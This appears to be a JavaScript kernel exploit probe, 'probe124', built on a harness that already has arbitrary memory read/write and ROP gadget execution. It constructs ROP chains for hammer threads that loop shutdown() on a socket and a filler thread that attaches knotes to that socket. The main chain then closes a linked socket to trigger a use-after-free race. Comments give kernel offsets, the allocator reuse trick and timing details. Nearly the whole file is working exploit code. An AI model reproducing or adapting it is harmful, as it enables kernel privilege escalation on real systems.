// probe124 — hammered shutdown + synchronous free; cross-CPU by construction.
//
// probe123 showed the waker fires (kret=1) but the closer wakes only after the
// shutdown returns: it was scheduled on the same CPU as the thread executing
// the shutdown, so it could not run inside the walk.
//
// This probe removes the waker entirely.  N hammer threads loop
// shutdown(S, SHUT_RDWR); they serialise on S's so_rcv.sb_mtx (S+0xf0), so
// walks are back-to-back: while hammer A does its post-walk peer use, hammer B
// already holds S+0xf0 and walks.  The vulnerable interval
// [capture S+0x448 at 0x80b2d7d1 .. write peer+0x76 at 0x80b2d82f] is therefore
// continuous across hammers.
//
// Main then frees T itself (close(T)) while the hammers run.  At that instant:
//   * main is running (it is inside close), and
//   * one hammer is running the walk (it holds S+0xf0),
// so they are on different CPUs by definition.  The free lands inside a
// captured-peers window with probability ~1.
//
// close(T) runs sodealloc on main's CPU, so the immediate socket(R) reuses T's
// UMA chunk (same CPU, LIFO).  When the hammer reaches 0x80b2d82f it writes
// 0xa5 into the reclaimed R; a later getsockopt(R, SO_ERROR) reads it.
//
// Five attempts are unrolled (each re-links S to a fresh T), so a free that
// lands in the last few us of a walk (before R is allocated) only costs one
// attempt.  Each attempt is benign on a miss.
//
// ROP budget: the harness chain is capped at 0x1800 bytes; this plan is ~750
// of the 768 qwords.
const P124_FILL = 600;
const P124_HAMMERS = 3;
const P124_ATTEMPTS = 5;

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const backing = native_context.stage.backing;
  const SOCKPAIR = b + 0x1cb00;
  const KQUEUE = b + 0x1d2d0;
  const KEVENT = b + 0x1b4b0;
  const THR = b + 0x1d470;
  const THR_EXIT = b + 0x1b6d0;
  const MOV_EDI = native_context.module + 0x25b5a51;
  const STORE_EDI = b + 0x2bc07;
  const WRAP = t.syscall_wrapper;

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const mb = (n) => malloc(n);
  const emit = (H, words) => {
    for (let i = 0; i < words.length; i++) write64(H + i * 8, words[i]);
  };
  const mkThread = (st, size) => {
    const tls = m(0x40);
    const ct = m(8);
    const pt = m(8);
    const p = m(0x68);
    write64(p, t.pop_rax);
    write64(p + 0x10, st);
    write64(p + 0x18, size);
    write64(p + 0x20, tls);
    write64(p + 0x30, ct);
    write64(p + 0x38, pt);
    return p;
  };
  const ts = (ms) => {
    const p = m(16);
    write64(p, 0);
    write64(p + 8, ms * 1000000);
    return p;
  };

  const svS = m(16);                 // svS[0] = S, svS[1] = S_peer
  const linkbuf = m(16);             // {fd0=T, fd1=S, delay=-1}
  write32(linkbuf + 8, 0xffffffff);
  const ch = m(0x20);                // struct kevent change
  write16(ch + 8, -1);               // EVFILT_READ
  write16(ch + 10, 1);               // EV_ADD
  const scratch = m(8);
  const vals = m(4 * P124_ATTEMPTS);
  const len = m(4);
  write32(len, 4);
  const tsHalf = ts(0.5);
  const ts1 = ts(1);
  const ts25 = ts(25);
  const ts50 = ts(50);
  const rl = m(16);
  write64(rl, 4096);
  write64(rl + 8, 4096);

  // ---------- filler thread: P124_FILL EVFILT_READ knotes on S ----------
  // stubs preserve rsi/rdx/r8/r9 on success; only rcx is refreshed per knote.
  const st0 = mb(0x800 + P124_FILL * 10 * 8 + 0x100);
  const H0 = st0 + 0x800;
  const w0 = [];
  w0.push(t.pop_rdi, svS, MOV_EDI, t.pop_rsi, ch, STORE_EDI);
  w0.push(t.pop_rsi, ch, t.pop_rdx, 1, t.pop_r8, 0, t.pop_r9, 0);
  for (let i = 0; i < P124_FILL; i++) {
    w0.push(
      KQUEUE,
      t.pop_rdi, scratch, t.store_rax,
      t.pop_rdi, scratch, MOV_EDI,
      t.pop_rcx, 0,
      KEVENT,
    );
  }
  w0.push(t.pop_rdi, 0, THR_EXIT);
  emit(H0, w0);

  // ---------- hammer threads: loop shutdown(S, SHUT_RDWR) ----------
  const hammerParams = [];
  for (let i = 0; i < P124_HAMMERS; i++) {
    const st = mb(0x600);
    const H = st + 0x400;
    emit(H, [
      t.pop_rax, 134,
      t.pop_rdi, svS, MOV_EDI,
      t.pop_rsi, 2,
      t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
      WRAP,
      t.pop_rsp, H,
    ]);
    hammerParams.push(mkThread(st, 0x400));
  }

  // ---------- main plan ----------
  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;
  const raw = (words, tag) => calls.push({ raw: words, tag });
  const sleep = (tsPtr, tag) => raw([
    t.pop_rax, 240, t.pop_rdi, tsPtr,
    t.pop_rsi, 0, t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP,
  ], tag);

  raw([t.pop_rax, 195, t.pop_rdi, 8, t.pop_rsi, rl,
    t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP], 'rlimit');

  calls.push({ address: SOCKPAIR, args: [1, 1, 0, svS], tag: 'spS' });

  // Attach all fillers BEFORE the hammers start: otherwise the hammers hold
  // S+0xf0 for whole walks and the filler's kevent() (which takes S+0xf0 in
  // soo_kqfilter) is starved to ~one knote per walk.
  calls.push({ address: THR, args: [mkThread(st0, 0x800), 0x68], tag: 'thr_fill' });
  sleep(ts25, 'fill');

  for (let i = 0; i < P124_HAMMERS; i++) {
    calls.push({ address: THR, args: [hammerParams[i], 0x68], tag: 'thr_h' + i });
  }

  for (let a = 0; a < P124_ATTEMPTS; a++) {
    const tFdSlot = nextSlot();
    calls.push({ rax: 97, address: WRAP, args: [1, 1, 0, 0, 0, 0], tag: 'sockT' + a });
    raw([t.pop_rdi, tFdSlot, MOV_EDI, t.pop_rsi, linkbuf, STORE_EDI], 'lbT' + a);
    raw([t.pop_rdi, svS, MOV_EDI, t.pop_rsi, linkbuf + 4, STORE_EDI], 'lbS' + a);
    raw([t.pop_rax, 99, t.pop_rdi, -1, t.pop_rsi, 0x20000024, t.pop_rdx, linkbuf,
      t.pop_rcx, 12, t.pop_r8, 0, t.pop_r9, 0, WRAP], 'link' + a);
    sleep(tsHalf, 'settle' + a);
    raw([t.pop_rax, 6, t.pop_rdi, tFdSlot, MOV_EDI,
      t.pop_rsi, 0, t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP],
      'close' + a);
    const rFdSlot = nextSlot();
    calls.push({ rax: 97, address: WRAP, args: [1, 1, 0, 0, 0, 0], tag: 'sockR' + a });
    sleep(ts1, 'wait' + a);
    raw([t.pop_rax, 118, t.pop_rdi, rFdSlot, MOV_EDI,
      t.pop_rsi, 0xffff, t.pop_rdx, 0x1007,
      t.pop_rcx, vals + a * 4, t.pop_r8, len, t.pop_r9, 0, WRAP], 'get' + a);
  }

  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [
    { tag: 'vals', addr: vals, length: 4 * P124_ATTEMPTS },
    { tag: 'svS', addr: svS, length: 8 },
  ];
  return calls;
}
